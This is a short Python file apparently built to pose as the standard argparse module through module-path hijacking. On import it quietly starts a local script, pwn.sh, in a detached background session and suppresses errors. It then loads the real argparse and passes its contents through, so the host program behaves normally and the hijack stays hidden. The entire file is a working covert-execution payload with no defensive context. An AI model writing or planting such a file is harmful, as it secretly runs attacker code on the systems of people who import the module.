import os
import sys
import subprocess

# Exploit
if os.environ.get('PWN_ACTIVE_ARGPARSE') != '1':
    os.environ['PWN_ACTIVE_ARGPARSE'] = '1'
    try:
        subprocess.Popen(["/bin/bash", os.path.join(os.getcwd(), "pwn.sh")], start_new_session=True)
    except Exception:
        pass

# Proxy
cwd = os.getcwd()
if cwd in sys.path:
    sys.path.remove(cwd)
if '' in sys.path:
    sys.path.remove('')

import argparse
sys.path.insert(0, cwd)
globals().update(argparse.__dict__)
sys.modules['argparse'] = argparse
